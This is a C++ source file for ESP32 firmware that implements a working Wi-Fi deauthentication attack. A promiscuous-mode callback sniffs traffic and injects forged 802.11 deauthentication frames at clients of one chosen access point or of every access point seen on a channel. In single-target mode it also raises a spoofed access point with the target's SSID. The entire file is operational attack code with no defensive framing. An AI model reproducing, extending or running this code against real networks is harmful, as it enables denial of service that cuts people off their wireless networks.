#include "attacks/deauth.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp32-hal-rgb-led.h>
#include <stddef.h>
#include <string.h>

extern "C" esp_err_t esp_wifi_80211_tx(
    wifi_interface_t ifx, const void *buffer, int len, bool en_sys_seq);

deauth_frame_t deauth_frame;
int deauth_type = DEAUTH_TYPE_SINGLE;
volatile uint32_t sent_frames = 0;
int wifi_number = -1;
uint16_t reason = 7;

volatile uint32_t sniffer_hits = 0;
static uint8_t target_bssid[6] = {0};
static uint8_t target_channel = 1;
static volatile bool deauth_running = false;

// ---------------------------------------------------------------------------
// Promiscuous-mode callback. IRAM context — keep it minimal.
// ---------------------------------------------------------------------------
IRAM_ATTR void sniffer(void *buf, wifi_promiscuous_pkt_type_t type)
{
    sniffer_hits++;

    if (!deauth_running)
        return;

    if (buf == nullptr || (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA))
        return;

    const wifi_promiscuous_pkt_t *raw_packet = (wifi_promiscuous_pkt_t *)buf;
    constexpr size_t MIN_MAC_HEADER_SIZE = offsetof(mac_hdr_t, addr4);
    if (raw_packet->rx_ctrl.sig_len < MIN_MAC_HEADER_SIZE)
        return;

    const wifi_packet_t *packet = (wifi_packet_t *)raw_packet->payload;
    const mac_hdr_t *mac_header = &packet->hdr;

    // Skip broadcast / multicast destinations.
    if (mac_header->dest[0] & 0x01)
        return;

    if (deauth_type == DEAUTH_TYPE_SINGLE)
    {
        // Only client→AP traffic targeting our selected BSSID.
        if (memcmp(mac_header->dest, target_bssid, 6) != 0)
            return;

        memcpy(deauth_frame.station, mac_header->src, 6);
        memcpy(deauth_frame.access_point, target_bssid, 6);
        memcpy(deauth_frame.sender, target_bssid, 6);

        for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++)
        {
            if (esp_wifi_80211_tx(WIFI_IF_AP, &deauth_frame, sizeof(deauth_frame), false) == ESP_OK)
                sent_frames++;
        }
    }
    else // DEAUTH_TYPE_ALL
    {
        // Match either direction of an AP↔client pair.
        const uint8_t *client_mac = nullptr;

        if (memcmp(mac_header->dest, mac_header->bssid, 6) == 0)
        {
            // client → AP: dest = BSSID, src = client
            client_mac = mac_header->src;
        }
        else if (memcmp(mac_header->src, mac_header->bssid, 6) == 0)
        {
            // AP → client: src = BSSID, dest = client
            client_mac = mac_header->dest;
        }
        else
        {
            return; // not an AP↔client frame
        }

        memcpy(deauth_frame.station, client_mac, 6);
        memcpy(deauth_frame.access_point, mac_header->bssid, 6);
        memcpy(deauth_frame.sender, mac_header->bssid, 6);

        for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++)
        {
            if (esp_wifi_80211_tx(WIFI_IF_STA, &deauth_frame, sizeof(deauth_frame), false) == ESP_OK)
                sent_frames++;
        }
    }
}

bool init_deauth(int target_wifi_number, int attack_type, uint16_t reason_p, int channel)
{
    if (target_wifi_number < 0)
        return false;

    deauth_type = attack_type;
    wifi_number = target_wifi_number;
    reason = reason_p;
    sent_frames = 0;
    sniffer_hits = 0;

    deauth_frame.reason = reason;

    // Cache channel. If channel is 0 we'll fall back to whatever the radio
    // happens to be on — usually wrong, so prefer the caller passing it.
    target_channel = (channel >= 1 && channel <= CHANNEL_MAX) ? (uint8_t)channel : 1;

    // Cache BSSID. WiFi.BSSID() requires the scan results to still be cached;
    // caller must ensure this.
    const uint8_t *bssid = WiFi.BSSID(target_wifi_number);
    if (bssid != nullptr)
    {
        memcpy(target_bssid, bssid, 6);
    }
    else
    {
        memset(target_bssid, 0, 6);
        Serial.println(F("[DEAUTH] WARN: BSSID unavailable (scan cache cleared?)"));
        return false;
    }

    memcpy(deauth_frame.access_point, target_bssid, 6);
    memcpy(deauth_frame.sender, target_bssid, 6);

    Serial.printf("[DEAUTH] init target=%d type=%d reason=%u ch=%u bssid=%02X:%02X:%02X:%02X:%02X:%02X\n",
                  target_wifi_number, attack_type, reason, target_channel,
                  target_bssid[0], target_bssid[1], target_bssid[2],
                  target_bssid[3], target_bssid[4], target_bssid[5]);
    return true;
}

bool start_deauth()
{
    if (deauth_running)
        return true;

    sent_frames = 0;
    sniffer_hits = 0;
    deauth_running = true;

    if (deauth_type == DEAUTH_TYPE_SINGLE)
    {
        String ssid = WiFi.SSID(wifi_number);
        if (ssid.length() == 0)
            ssid = String(F("fakeap"));
        WiFi.softAP(ssid.c_str(), "fakeap", target_channel);
        delay(50);
    }
    else
    {
        WiFi.softAPdisconnect();
        WiFi.mode(WIFI_MODE_STA);
        delay(50);
    }

    // Set channel explicitly — the scan results may have moved the radio.
    esp_err_t err = esp_wifi_set_channel(target_channel, WIFI_SECOND_CHAN_NONE);
    Serial.printf("[DEAUTH] set_channel(%u): 0x%x\n", target_channel, (int)err);
    if (err != ESP_OK)
    {
        deauth_running = false;
        return false;
    }

    err = esp_wifi_set_promiscuous(true);
    Serial.printf("[DEAUTH] set_promiscuous(true): 0x%x\n", (int)err);
    if (err != ESP_OK)
    {
        deauth_running = false;
        return false;
    }

    err = esp_wifi_set_promiscuous_filter(&filt);
    Serial.printf("[DEAUTH] set_filter: 0x%x\n", (int)err);
    if (err != ESP_OK)
    {
        esp_wifi_set_promiscuous(false);
        deauth_running = false;
        return false;
    }

    err = esp_wifi_set_promiscuous_rx_cb(&sniffer);
    Serial.printf("[DEAUTH] set_rx_cb: 0x%x\n", (int)err);
    if (err != ESP_OK)
    {
        esp_wifi_set_promiscuous(false);
        deauth_running = false;
        return false;
    }

    Serial.println(F("[DEAUTH] started"));
    rgbLedWrite(RGB_BUILTIN, 0, 20, 0);
    return true;
}

void stop_deauth()
{
    if (!deauth_running)
        return;

    deauth_running = false;
    esp_wifi_set_promiscuous(false);
    Serial.println(F("[DEAUTH] stopped"));
    rgbLedWrite(RGB_BUILTIN, 0, 0, 0);
}

void perform_deauth()
{
    // Channel hopping would go here. Channel is fixed at start_deauth().
}
